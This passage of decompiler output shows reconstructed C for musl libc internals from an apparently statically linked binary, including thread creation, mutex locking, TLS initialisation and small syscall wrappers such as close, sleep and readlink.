  pthread_t pVar4;
  long *plVar5;
  int *piVar6;
  long lVar7;
  size_t __n;
  size_t __len;
  void *pvVar8;
  code *pcVar9;
  void *__s;
  ulong uVar10;
  ulong uVar11;
  long *in_FS_OFFSET;
  void *local_120;
  ulong uStack_100;
  undefined1 local_f8 [16];
  undefined8 local_c8 [17];
  long local_40;
  
  local_40 = in_FS_OFFSET[5];
  iVar3 = 0x26;
  local_f8 = (undefined1  [16])0x0;
  if (__libc == '\0') goto LAB_0010d57f;
  lVar1 = *in_FS_OFFSET;
  if (DAT_00118501 == '\0') {
    plVar5 = (long *)__ofl_lock();
    for (lVar7 = *plVar5; lVar7 != 0; lVar7 = *(long *)(lVar7 + 0x70)) {
      if (*(int *)(lVar7 + 0x8c) < 0) {
        *(undefined4 *)(lVar7 + 0x8c) = 0;
      }
    }
    __ofl_unlock();
    if ((dummy_file != 0) && (*(int *)(dummy_file + 0x8c) < 0)) {
      *(undefined4 *)(dummy_file + 0x8c) = 0;
    }
    if ((dummy != 0) && (*(int *)(dummy + 0x8c) < 0)) {
      *(undefined4 *)(dummy + 0x8c) = 0;
    }
    if ((dummy != 0) && (*(int *)(dummy + 0x8c) < 0)) {
      *(undefined4 *)(dummy + 0x8c) = 0;
    }
    local_c8[0] = 0x300000000;
    syscall();
    *(undefined8 **)(lVar1 + 0x80) = &dummy_tsd;
    dummy_0(1,local_c8,0);
    DAT_00118501 = '\x01';
  }
  if ((long)__attr - 1U < 0xfffffffffffffffe) {
    __len = __attr->__align;
    uStack_100 = SUB168(*(undefined1 (*) [16])__attr,8);
    local_f8 = *(undefined1 (*) [16])(__attr->__size + 0x10);
    dummy_0();
  }
  else {
    dummy_0();
    __len = (size_t)__default_stacksize;
    uStack_100 = (ulong)__default_guardsize;
  }
  if (local_f8._0_8_ == 0) {
    uVar11 = uStack_100 + 0xfff & 0xfffffffffffff000;
    uVar10 = dummy + 0xfff + DAT_00118518 + __len & 0xfffffffffffff000;
    __len = uVar10 + uVar11;
    if (uVar11 == 0) {
      __addr = mmap((void *)0x0,__len,3,0x22,-1,0);
      if (__addr != (void *)0xffffffffffffffff) {
        lVar7 = (__len - dummy) + (long)__addr;
        local_120 = __addr;
LAB_0010d681:
        pvVar8 = (void *)(lVar7 - DAT_00118518);
        __s = pvVar8;
        goto LAB_0010d3a6;
      }
    }
    else {
      __addr = mmap((void *)0x0,__len,0,0x22,-1,0);
      if (__addr != (void *)0xffffffffffffffff) {
        iVar3 = mprotect((void *)((long)__addr + uVar11),uVar10,3);
        if ((iVar3 == 0) || (piVar6 = __errno_location(), *piVar6 == 0x26)) {
          lVar7 = (__len - dummy) + (long)__addr;
          local_120 = (void *)((long)__addr + uVar11);
          goto LAB_0010d681;
        }
        munmap(__addr,__len);
      }
    }
LAB_0010d849:
    dummy_0();
    iVar3 = 0xb;
    goto LAB_0010d57f;
  }
  local_120 = (void *)(local_f8._0_8_ - __len);
  __s = (void *)(local_f8._0_8_ & 0xfffffffffffffff0);
  __n = dummy + DAT_00118518;
  if ((__n < __len >> 3) && (__n < 0x800)) {
    lVar7 = (long)__s - dummy;
    __s = (void *)(lVar7 - DAT_00118518);
    memset(__s,0,__n);
    if (lVar7 == 0) goto LAB_0010d34c;
    uVar11 = 0;
    pvVar8 = (void *)(lVar7 - DAT_00118518);
    __addr = (void *)0x0;
  }
  else {
    __len = __n + 0xfff & 0xfffffffffffff000;
LAB_0010d34c:
    __addr = mmap((void *)0x0,__len,3,0x22,-1,0);
    if (__addr == (void *)0xffffffffffffffff) goto LAB_0010d849;
    lVar7 = (__len - dummy) + (long)__addr;
    pvVar8 = (void *)(lVar7 - DAT_00118518);
    if (__s == (void *)0x0) {
      uVar11 = 0;
      local_120 = __addr;
      goto LAB_0010d681;
    }
    uVar11 = 0;
  }
LAB_0010d3a6:
  pVar4 = __copy_tls(pvVar8);
  *(void **)(pVar4 + 0x48) = __addr;
  *(size_t *)(pVar4 + 0x50) = __len;
  *(void **)(pVar4 + 0x58) = __s;
  *(pthread_t *)pVar4 = pVar4;
  *(long *)(pVar4 + 0x60) = (long)__s - (long)local_120;
  *(ulong *)(pVar4 + 0x68) = uVar11;
  *(long *)(pVar4 + 0x80) = lVar7;
  *(undefined **)(pVar4 + 0xa8) = &DAT_00118538;
  if (local_f8._8_4_ == 0) {
    *(undefined4 *)(pVar4 + 0x38) = 2;
  }
  else {
    *(undefined4 *)(pVar4 + 0x38) = 3;
  }
  uVar10 = (ulong)__s & 0xfffffffffffffff8;
  *(pthread_t *)(pVar4 + 0x88) = pVar4 + 0x88;
  *(undefined8 *)(pVar4 + 0x28) = *(undefined8 *)(lVar1 + 0x28);
  *(undefined8 *)(pVar4 + 0x20) = *(undefined8 *)(lVar1 + 0x20);
  *(__start_routine **)(uVar10 - 0x20) = __start_routine;
  *(void **)(uVar10 - 0x18) = __arg;
  *(uint *)(uVar10 - 0x10) = (uint)(local_f8._12_4_ != 0);
  __block_app_sigs(local_c8);
  memcpy((void *)(uVar10 - 8),local_c8,8);
  *(ulong *)(uVar10 - 8) = *(ulong *)(uVar10 - 8) & 0xfffffffeffffffff;
  __tl_lock();
  if (DAT_00118504 == 0) {
    DAT_00118503 = 1;
  }
  pcVar9 = start;
  if (__attr == (pthread_attr_t *)0xffffffffffffffff) {
    pcVar9 = start_c11;
  }
  DAT_00118504 = DAT_00118504 + 1;
  iVar2 = __clone(pcVar9,uVar10 - 0x20,0x7d0f00,uVar10 - 0x20,pVar4 + 0x30,pVar4,&__thread_list_lock
                 );
  if (iVar2 < 0) {
    iVar3 = -0xb;
    DAT_00118504 = DAT_00118504 + -1;
    iVar2 = -0xb;
    if (DAT_00118504 != 0) goto LAB_0010d51b;
    DAT_00118503 = 0;
    if (tl_lock_count != 0) goto LAB_0010d6d0;
LAB_0010d529:
    iVar3 = iVar2;
    __thread_list_lock = tl_lock_count;
    LOCK();
    UNLOCK();
    if (tl_lock_waiters != 0) {
      syscall();
    }
  }
  else {
    if (local_f8._12_4_ != 0) {
      syscall();
      iVar2 = 0x90;
      LOCK();
      iVar3 = *(int *)(uVar10 - 0x10);
      *(int *)(uVar10 - 0x10) = 3;
      UNLOCK();
      if (iVar3 == 2) {
        syscall();
      }
      __wait(uVar10 - 0x10,0,3,0);
    }
    lVar7 = *(long *)(lVar1 + 0x18);
    *(long *)(pVar4 + 0x10) = lVar1;
    *(long *)(pVar4 + 0x18) = lVar7;
    *(pthread_t *)(lVar7 + 0x10) = pVar4;
    *(pthread_t *)(*(long *)(pVar4 + 0x10) + 0x18) = pVar4;
LAB_0010d51b:
    iVar3 = iVar2;
    iVar2 = iVar3;
    if (tl_lock_count == 0) goto LAB_0010d529;
LAB_0010d6d0:
    tl_lock_count = tl_lock_count + -1;
  }
  __restore_sigs(local_c8);
  dummy_0();
  if (iVar3 < 0) {
    if (__addr != (void *)0x0) {
      munmap(__addr,__len);
    }
    iVar3 = -iVar3;
  }
  else {
    *__newthread = pVar4;
    iVar3 = 0;
  }
LAB_0010d57f:
  if (local_40 == in_FS_OFFSET[5]) {
    return iVar3;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: pthread_mutex_lock @ 0010d990
// ---------------------------------------------------------

int pthread_mutex_lock(pthread_mutex_t *__mutex)

{
  uint uVar1;
  int iVar2;
  
  if (((__mutex->__data).__lock & 0xfU) == 0) {
    LOCK();
    uVar1 = (__mutex->__data).__count;
    if (uVar1 == 0) {
      (__mutex->__data).__count = 0x10;
      uVar1 = 0;
    }
    UNLOCK();
    if (uVar1 == 0) {
      return 0;
    }
  }
  iVar2 = pthread_mutex_timedlock(__mutex,(timespec *)0x0);
  return iVar2;
}


// ---------------------------------------------------------
// Function: pthread_mutex_timedlock @ 0010d9c0
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010db4a) */
/* WARNING: Removing unreachable block (ram,0x0010db55) */
/* WARNING: Removing unreachable block (ram,0x0010dbaa) */
/* WARNING: Removing unreachable block (ram,0x0010dbaf) */
/* WARNING: Removing unreachable block (ram,0x0010dbb9) */
/* WARNING: Removing unreachable block (ram,0x0010dbc0) */
/* WARNING: Removing unreachable block (ram,0x0010dbd7) */
/* WARNING: Removing unreachable block (ram,0x0010dbeb) */

int pthread_mutex_timedlock(pthread_mutex_t *__mutex,timespec *__abstime)

{
  long lVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  long *in_FS_OFFSET;
  undefined4 local_34;
  long local_30;
  
  uVar4 = (__mutex->__data).__lock;
  local_30 = in_FS_OFFSET[5];
  if ((uVar4 & 0xf) == 0) {
    LOCK();
    uVar2 = (__mutex->__data).__count;
    if (uVar2 == 0) {
      (__mutex->__data).__count = 0x10;
      uVar2 = 0;
    }
    UNLOCK();
    if (uVar2 == 0) goto LAB_0010dac0;
    uVar4 = (__mutex->__data).__lock;
  }
  uVar2 = pthread_mutex_trylock(__mutex);
  if (uVar2 == 0x10) {
    if ((uVar4 & 8) == 0) {
      iVar3 = 100;
      do {
        if (((__mutex->__data).__count == 0) || ((__mutex->__data).__owner != 0)) break;
        iVar3 = iVar3 + -1;
      } while (iVar3 != 0);
      do {
        do {
          uVar2 = pthread_mutex_trylock(__mutex);
          if (uVar2 != 0x10) goto LAB_0010dac0;
          uVar2 = (__mutex->__data).__count;
        } while (((uVar2 & 0x3fffffff) == 0) && ((uVar2 == 0 || ((uVar4 & 4) != 0))));
        if (((uVar4 & 3) == 2) && (*(uint *)(*in_FS_OFFSET + 0x30) == (uVar2 & 0x3fffffff))) {
          uVar2 = 0x23;
          break;
        }
        LOCK();
        (__mutex->__data).__owner = (__mutex->__data).__owner + 1;
        UNLOCK();
        LOCK();
        if (uVar2 == (__mutex->__data).__count) {
          (__mutex->__data).__count = uVar2 | 0x80000000;
        }
        UNLOCK();
        uVar2 = __timedwait(&(__mutex->__data).__count,uVar2 | 0x80000000,0,__abstime,~uVar4 & 0x80)
        ;
        LOCK();
        (__mutex->__data).__owner = (__mutex->__data).__owner + -1;
        UNLOCK();
      } while ((uVar2 & 0xfffffffb) == 0);
    }
    else {
      lVar1 = *in_FS_OFFSET;
      if ((~(__mutex->__data).__lock & 0x80U) == 0) {
        *(__pthread_internal_list ***)(lVar1 + 0x98) = &(__mutex->__data).__list.__next;
      }
      syscall();
      *(undefined8 *)(lVar1 + 0x98) = 0;
      do {
        local_34 = 0;
        iVar3 = __timedwait(&local_34,0,0,__abstime,1);
      } while (iVar3 != 0x6e);
      uVar2 = 0x6e;
    }
  }
LAB_0010dac0:
  if (local_30 == in_FS_OFFSET[5]) {
    return uVar2;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: __pthread_mutex_trylock_owner @ 0010dc20
// ---------------------------------------------------------

undefined8 __pthread_mutex_trylock_owner(uint *param_1)

{
  long lVar1;
  long lVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  long *in_FS_OFFSET;
  
  uVar5 = param_1[1];
  lVar1 = *in_FS_OFFSET;
  uVar4 = *(uint *)(lVar1 + 0x30);
  uVar6 = *param_1;
  uVar3 = uVar5 & 0x3fffffff;
  if (uVar4 == uVar3) {
    if (((uVar6 & 8) == 0) || (-1 < (int)param_1[5])) {
      if ((uVar6 & 3) == 1) {
        if (param_1[5] < 0x7fffffff) {
          param_1[5] = param_1[5] + 1;
          return 0;
        }
        return 0xb;
      }
      goto LAB_0010dc48;
    }
    param_1[5] = 0;
    uVar5 = uVar5 & 0x40000000;
  }
  else {
LAB_0010dc48:
    if (uVar3 == 0x3fffffff) {
      return 0x83;
    }
    if (uVar3 != 0) {
      return 0x10;
    }
    if ((uVar5 != 0) && ((uVar6 & 4) == 0)) {
      return 0x10;
    }
    if ((uVar6 & 0x80) != 0) {
      if (*(long *)(lVar1 + 0x90) == 0) {
        *(undefined8 *)(lVar1 + 0x90) = 0xffffffffffffffe4;
        syscall();
      }
      if (param_1[2] != 0) {
        uVar4 = uVar4 | 0x80000000;
      }
      *(uint **)(lVar1 + 0x98) = param_1 + 8;
    }
    LOCK();
    uVar3 = param_1[1];
    if (uVar5 == uVar3) {
      param_1[1] = uVar5 & 0x40000000 | uVar4;
      uVar3 = uVar5;
    }
    UNLOCK();
    if (uVar5 != uVar3) {
      *(undefined8 *)(lVar1 + 0x98) = 0;
      if ((~uVar6 & 0xc) != 0) {
        return 0x10;
      }
      uVar6 = param_1[2];
      goto joined_r0x0010dd3a;
    }
    if ((uVar6 & 8) == 0) goto LAB_0010dd7e;
  }
  if (param_1[2] == 0) {
LAB_0010dd7e:
    lVar2 = *(long *)(lVar1 + 0x88);
    *(long *)(param_1 + 8) = lVar2;
    *(long *)(param_1 + 6) = lVar1 + 0x88;
    if (lVar1 + 0x88 != lVar2) {
      *(uint **)(lVar2 + -8) = param_1 + 8;
    }
    *(uint **)(lVar1 + 0x88) = param_1 + 8;
    *(undefined8 *)(lVar1 + 0x98) = 0;
    if (uVar5 != 0) {
      param_1[5] = 0;
      return 0x82;
    }
    return 0;
  }
  syscall();
  *(undefined8 *)(lVar1 + 0x98) = 0;
  uVar6 = uVar6 & 4;
joined_r0x0010dd3a:
  if (uVar6 != 0) {
    return 0x83;
  }
  return 0x10;
}


// ---------------------------------------------------------
// Function: pthread_mutex_trylock @ 0010ddd0
// ---------------------------------------------------------

int pthread_mutex_trylock(pthread_mutex_t *__mutex)

{
  uint uVar1;
  int iVar2;
  
  if (((__mutex->__data).__lock & 0xfU) != 0) {
    iVar2 = __pthread_mutex_trylock_owner();
    return iVar2;
  }
  LOCK();
  uVar1 = (__mutex->__data).__count;
  if (uVar1 == 0) {
    (__mutex->__data).__count = 0x10;
    uVar1 = 0;
  }
  UNLOCK();
  return uVar1 & 0x10;
}


// ---------------------------------------------------------
// Function: pthread_mutex_unlock @ 0010ddf0
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010df20) */

int pthread_mutex_unlock(pthread_mutex_t *__mutex)

{
  int iVar1;
  long lVar2;
  __pthread_internal_list *p_Var3;
  __pthread_internal_list *p_Var4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  uint *puVar9;
  long *in_FS_OFFSET;
  
  iVar1 = (__mutex->__data).__owner;
  uVar5 = (__mutex->__data).__lock;
  uVar7 = ~uVar5 & 0x80;
  if ((uVar5 & 0xf) == 0) {
    LOCK();
    uVar5 = (__mutex->__data).__count;
    (__mutex->__data).__count = 0;
    UNLOCK();
  }
  else {
    uVar8 = (__mutex->__data).__count;
    lVar2 = *in_FS_OFFSET;
    if (*(uint *)(lVar2 + 0x30) != (uVar8 & 0x3fffffff)) {
      return 1;
    }
    if (((uVar5 & 3) == 1) && ((__mutex->__data).__spins != 0)) {
      (__mutex->__data).__spins = (__mutex->__data).__spins + -1;
      return 0;
    }
    uVar6 = 0;
    if ((uVar5 & 4) != 0) {
      uVar6 = -(uint)((uVar8 & 0x40000000) != 0) & 0x7fffffff;
    }
    if (uVar7 == 0) {
      *(__pthread_internal_list ***)(lVar2 + 0x98) = &(__mutex->__data).__list.__next;
      __vm_lock();
    }
    p_Var3 = (__mutex->__data).__list.__prev;
    p_Var4 = (__mutex->__data).__list.__next;
    p_Var3->__prev = p_Var4;
    if (p_Var4 != (__pthread_internal_list *)(lVar2 + 0x88)) {
      p_Var4[-1].__next = p_Var3;
    }
    puVar9 = (uint *)(ulong)(uVar5 & 8);
    if ((uVar5 & 8) != 0) {
      if (-1 < (int)uVar8) {
        LOCK();
        uVar5 = (__mutex->__data).__count;
        if (uVar8 == uVar5) {
          (__mutex->__data).__count = uVar6;
          uVar5 = uVar8;
        }
        UNLOCK();
        if (uVar8 == uVar5) goto LAB_0010dedc;
      }
      if (uVar6 != 0) {
        (__mutex->__data).__owner = -1;
        LOCK();
        UNLOCK();
      }
      puVar9 = &(__mutex->__data).__count;
      uVar8 = uVar7 | 7;
      syscall();
LAB_0010dedc:
      if (uVar7 == 0) {
        *(undefined8 *)(lVar2 + 0x98) = 0;
        __vm_unlock(puVar9,uVar8);
      }
      return 0;
    }
    LOCK();
    uVar5 = (__mutex->__data).__count;
    (__mutex->__data).__count = uVar6;
    UNLOCK();
    if (uVar7 == 0) {
      *(undefined8 *)(lVar2 + 0x98) = 0;
      __vm_unlock();
      if (iVar1 == 0 && -1 < (int)uVar5) {
        return 0;
      }
      goto LAB_0010df0a;
    }
  }
  if ((iVar1 == 0) && (-1 < (int)uVar5)) {
    return 0;
  }
LAB_0010df0a:
  syscall();
  return 0;
}


// ---------------------------------------------------------
// Function: pthread_sigmask @ 0010e010
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010e033) */
/* WARNING: Removing unreachable block (ram,0x0010e038) */

int pthread_sigmask(int __how,__sigset_t *__newmask,__sigset_t *__oldmask)

{
  int iVar1;
  
  if ((__newmask == (__sigset_t *)0x0) || (iVar1 = 0x16, (uint)__how < 3)) {
    syscall();
    iVar1 = -0xe;
  }
  return iVar1;
}


// ---------------------------------------------------------
// Function: dummy @ 0010e050
// ---------------------------------------------------------

void dummy(void)

{
  return;
}


// ---------------------------------------------------------
// Function: pthread_testcancel @ 0010e060
// ---------------------------------------------------------

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void pthread_testcancel(void)

{
  dummy();
  return;
}


// ---------------------------------------------------------
// Function: __vm_wait @ 0010e070
// ---------------------------------------------------------

void __vm_wait(void)

{
  if (vmlock == 0) {
    return;
  }
  do {
    __wait(&vmlock,&DAT_00118994,vmlock,1);
  } while (vmlock != 0);
  return;
}


// ---------------------------------------------------------
// Function: __vm_lock @ 0010e0c0
// ---------------------------------------------------------

void __vm_lock(void)

{
  LOCK();
  vmlock = vmlock + 1;
  UNLOCK();
  return;
}


// ---------------------------------------------------------
// Function: __vm_unlock @ 0010e0d0
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010e111) */

undefined1  [16] __vm_unlock(undefined8 param_1,undefined8 param_2,undefined8 param_3)

{
  uint uVar1;
  ulong uVar2;
  undefined1 auVar3 [16];
  
  uVar1 = vmlock;
  LOCK();
  uVar2 = (ulong)vmlock;
  vmlock = vmlock - 1;
  UNLOCK();
  if ((uVar1 == 1) && (uVar2 = (ulong)DAT_00118994, DAT_00118994 != 0)) {
    param_3 = 0x7fffffff;
    uVar2 = 0xca;
    syscall();
  }
  auVar3._8_8_ = param_3;
  auVar3._0_8_ = uVar2;
  return auVar3;
}


// ---------------------------------------------------------
// Function: __unmapself @ 0010e11e
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010e158) */
/* WARNING: Removing unreachable block (ram,0x0010e166) */

void __unmapself(undefined8 param_1,ulong param_2,undefined8 param_3,undefined8 param_4)

{
  syscall();
  syscall();
  *(undefined8 *)((param_2 & 0xfffffffffffffff0) - 8) = param_4;
  syscall();
  return;
}


// ---------------------------------------------------------
// Function: __clone @ 0010e12f
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010e158) */
/* WARNING: Removing unreachable block (ram,0x0010e166) */

void __clone(undefined8 param_1,ulong param_2,undefined8 param_3,undefined8 param_4)

{
  *(undefined8 *)((param_2 & 0xfffffffffffffff0) - 8) = param_4;
  syscall();
  return;
}


// ---------------------------------------------------------
// Function: time @ 0010e170
// ---------------------------------------------------------

time_t time(time_t *__timer)

{
  long in_FS_OFFSET;
  timespec local_28;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  clock_gettime(0,&local_28);
  if (__timer != (time_t *)0x0) {
    *__timer = local_28.tv_sec;
  }
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return local_28.tv_sec;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: dummy @ 0010e1c0
// ---------------------------------------------------------

undefined4 dummy(undefined4 param_1)

{
  return param_1;
}


// ---------------------------------------------------------
// Function: close @ 0010e1d0
// ---------------------------------------------------------

int close(int __fd)

{
  int iVar1;
  undefined4 in_register_0000003c;
  
  iVar1 = dummy(CONCAT44(in_register_0000003c,__fd));
  iVar1 = __syscall_cp(3,(long)iVar1,0,0,0,0,0);
  if (iVar1 == -4) {
    iVar1 = 0;
  }
  iVar1 = __syscall_ret((long)iVar1);
  return iVar1;
}


// ---------------------------------------------------------
// Function: getuid @ 0010e210
// ---------------------------------------------------------

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__uid_t getuid(void)

{
  syscall();
  return 0x66;
}


// ---------------------------------------------------------
// Function: pipe2 @ 0010e220
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010e23b) */
/* WARNING: Removing unreachable block (ram,0x0010e2c0) */
/* WARNING: Removing unreachable block (ram,0x0010e243) */
/* WARNING: Removing unreachable block (ram,0x0010e257) */
/* WARNING: Removing unreachable block (ram,0x0010e269) */
/* WARNING: Removing unreachable block (ram,0x0010e2e0) */
/* WARNING: Removing unreachable block (ram,0x0010e291) */

int pipe2(int *__pipedes,int __flags)

{
  int iVar1;
  
  if (__flags != 0) {
    syscall();
    iVar1 = __syscall_ret(0x125);
    return iVar1;
  }
  iVar1 = pipe(__pipedes);
  return iVar1;
}


// ---------------------------------------------------------
// Function: readlink @ 0010e310
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010e346) */

ssize_t readlink(char *__path,char *__buf,size_t __len)

{
  undefined4 uVar1;
  ssize_t sVar2;
  long in_FS_OFFSET;
  char local_11;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  if (__len == 0) {
    __buf = &local_11;
  }
  syscall();
  uVar1 = 0x59;
  if (__buf == &local_11) {
    uVar1 = 0;
  }
  sVar2 = __syscall_ret(uVar1);
  if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return sVar2;
}


// ---------------------------------------------------------
// Function: sleep @ 0010e380
// ---------------------------------------------------------

uint sleep(uint __seconds)

{
  int iVar1;
  uint uVar2;
  long in_FS_OFFSET;
  timespec local_28;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  local_28.tv_sec = (__time_t)__seconds;
  local_28.tv_nsec = 0;
  iVar1 = nanosleep(&local_28,&local_28);
  uVar2 = 0;
  if (iVar1 != 0) {
    uVar2 = (uint)local_28.tv_sec;
  }
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar2;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: usleep @ 0010e3e0
// ---------------------------------------------------------

int usleep(__useconds_t __useconds)

{
  int iVar1;
  long in_FS_OFFSET;
  timespec local_28;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  local_28.tv_sec = (ulong)(__useconds / 1000000);
  local_28.tv_nsec._0_4_ = (__useconds % 1000000) * 1000;
  local_28.tv_nsec._4_4_ = 0;
  iVar1 = nanosleep(&local_28,&local_28);
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return iVar1;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: __init_tp @ 0010e450
// ---------------------------------------------------------

undefined8 __init_tp(long param_1)

{
  undefined8 uVar1;
  int iVar2;
  
  *(long *)param_1 = param_1;
  iVar2 = __set_thread_area();
  if (-1 < iVar2) {
    if (iVar2 == 0) {
      __libc = 1;
    }
    *(undefined4 *)(param_1 + 0x38) = 2;
    syscall();
    *(undefined4 *)(param_1 + 0x30) = 0xda;
    *(undefined **)(param_1 + 0xa8) = &DAT_00118538;
    *(long *)(param_1 + 0x88) = param_1 + 0x88;
    uVar1 = __sysinfo;
    *(long *)(param_1 + 0x10) = param_1;
    *(long *)(param_1 + 0x18) = param_1;
    *(undefined8 *)(param_1 + 0x20) = uVar1;
    return 0;
  }
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: __copy_tls @ 0010e4c0
// ---------------------------------------------------------

ulong __copy_tls(undefined8 *param_1)

{
  long *plVar1;
  long *plVar2;
  ulong uVar3;
  
  uVar3 = -DAT_00118520 & (long)param_1 + DAT_00118518 + -200;
  if (DAT_00118510 != (long *)0x0) {
    plVar1 = DAT_00118510;
    plVar2 = param_1 + 1;
    do {
      *plVar2 = uVar3 - plVar1[5];
      memcpy((void *)(uVar3 - plVar1[5]),(void *)plVar1[1],plVar1[2]);
      plVar1 = (long *)*plVar1;
      plVar2 = plVar2 + 1;
    } while (plVar1 != (long *)0x0);
  }
  *param_1 = DAT_00118528;
  *(undefined8 **)(uVar3 + 8) = param_1;
  return uVar3;
}


// ---------------------------------------------------------
// Function: static_init_tls @ 0010e550
// ---------------------------------------------------------

void static_init_tls(long param_1)

{
  undefined8 uVar1;
  int iVar2;
  int *piVar3;
  long lVar4;
  ulong uVar5;
  long lVar6;
  undefined1 *puVar7;
  int *in_R8;
  int *piVar8;
  ulong in_R9;
  
  lVar4 = *(long *)(param_1 + 0x28);
  if (lVar4 != 0) {
    lVar6 = 0;
    piVar3 = *(int **)(param_1 + 0x18);
    piVar8 = (int *)0x0;
    do {
      while (iVar2 = *piVar3, in_R8 = piVar8, iVar2 != 6) {
        if (iVar2 == 2) {
          if (PTR__DYNAMIC_00117fe0 != (undefined *)0x0) {
            lVar6 = (long)PTR__DYNAMIC_00117fe0 - *(long *)(piVar3 + 4);
          }
        }
        else {
          in_R8 = piVar3;
          if ((iVar2 != 7) && (in_R8 = piVar8, iVar2 == 0x6474e551)) {
            uVar5 = *(ulong *)(piVar3 + 10);
            in_R9 = (ulong)__default_stacksize;
            if (in_R9 < uVar5) {
              in_R9 = 0x800000;
              if (0x800000 < uVar5) {
                uVar5 = 0x800000;
              }
              __default_stacksize = (uint)uVar5;
            }
          }
        }
        piVar3 = (int *)((long)piVar3 + *(long *)(param_1 + 0x20));
        lVar4 = lVar4 + -1;
        piVar8 = in_R8;
        if (lVar4 == 0) goto LAB_0010e5ac;
      }
      lVar6 = (long)*(int **)(param_1 + 0x18) - *(long *)(piVar3 + 4);
      piVar3 = (int *)((long)piVar3 + *(long *)(param_1 + 0x20));
      lVar4 = lVar4 + -1;
    } while (lVar4 != 0);
LAB_0010e5ac:
    if (in_R8 != (int *)0x0) {
      main_tls._16_8_ = *(undefined8 *)(in_R8 + 8);
      main_tls._8_8_ = lVar6 + *(long *)(in_R8 + 4);
      main_tls._24_8_ = *(undefined8 *)(in_R8 + 10);
      main_tls._32_8_ = *(undefined8 *)(in_R8 + 0xc);
      DAT_00118528 = 1;
      DAT_00118510 = main_tls;
    }
  }
  uVar5 = main_tls._32_8_ - 1;
  main_tls._24_8_ = (-(main_tls._8_8_ + main_tls._24_8_) & uVar5) + main_tls._24_8_;
  lVar4 = main_tls._32_8_ + 0xdf;
  if ((ulong)main_tls._32_8_ < 8) {
    main_tls._32_8_ = 8;
    lVar4 = 0xe7;
  }
  puVar7 = builtin_tls;
  DAT_00118518 = main_tls._24_8_ + lVar4 & 0xfffffffffffffff8;
  if (0x150 < DAT_00118518) {
    in_R9 = 0;
    in_R8 = (int *)0xffffffffffffffff;
    lVar4 = 3;
    syscall();
    puVar7 = (undefined1 *)0x9;
  }
  DAT_00118520 = main_tls._32_8_;
  main_tls._40_8_ = main_tls._24_8_;
  lVar4 = __copy_tls(puVar7,DAT_00118518,lVar4,uVar5,in_R8,in_R9);
  *(long *)lVar4 = lVar4;
  iVar2 = __set_thread_area(lVar4);
  if (iVar2 < 0) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if (iVar2 == 0) {
    __libc = 1;
  }
  *(undefined4 *)(lVar4 + 0x38) = 2;
  syscall();
  *(undefined4 *)(lVar4 + 0x30) = 0xda;
  *(undefined **)(lVar4 + 0xa8) = &DAT_00118538;
  *(long *)(lVar4 + 0x88) = lVar4 + 0x88;
  uVar1 = __sysinfo;
  *(long *)(lVar4 + 0x10) = lVar4;
  *(long *)(lVar4 + 0x18) = lVar4;
  *(undefined8 *)(lVar4 + 0x20) = uVar1;
  return;
}


// ---------------------------------------------------------
// Function: strerror_l @ 0010e760
// ---------------------------------------------------------

char * strerror_l(int __errnum,__locale_t __l)

{
  char *pcVar1;
  
  pcVar1 = "No error information";
  if ((uint)__errnum < 0x84) {
    pcVar1 = "No error information" + *(ushort *)(errmsgidx + (long)__errnum * 2);
  }
  pcVar1 = (char *)__lctrans(pcVar1,__l->__locales[5]);
  return pcVar1;
}


// ---------------------------------------------------------
// Function: strerror @ 0010e790
// ---------------------------------------------------------

char * strerror(int __errnum)

{
  char *pcVar1;
  long *in_FS_OFFSET;
  
  pcVar1 = strerror_l(__errnum,*(__locale_t *)(*in_FS_OFFSET + 0xa8));
  return pcVar1;
}


// ---------------------------------------------------------
// Function: _Exit @ 0010e7b0
// ---------------------------------------------------------

void _Exit(int __status)

{
  syscall();
  do {
    syscall();
  } while( true );
}


// ---------------------------------------------------------
// Function: __intscan @ 0010e800
// ---------------------------------------------------------

ulong __intscan(long param_1,uint param_2,int param_3,ulong param_4)

{
  byte bVar1;
  byte *pbVar2;
  undefined1 auVar3 [16];
  uint uVar4;
  int iVar5;
  long lVar6;
  ulong uVar7;
  ulong uVar8;
  int *piVar9;
  byte bVar10;
  ulong uVar11;
  ulong uVar12;
  uint uVar13;
  uint uVar14;
  ulong uVar15;
  int iVar16;
  
  if ((0x24 < param_2) || (param_2 == 1)) goto LAB_0010e959;
  do {
    pbVar2 = *(byte **)(param_1 + 8);
    if (pbVar2 == *(byte **)(param_1 + 0xb8)) {
      uVar4 = __shgetc(param_1);
    }
    else {
      *(byte **)(param_1 + 8) = pbVar2 + 1;
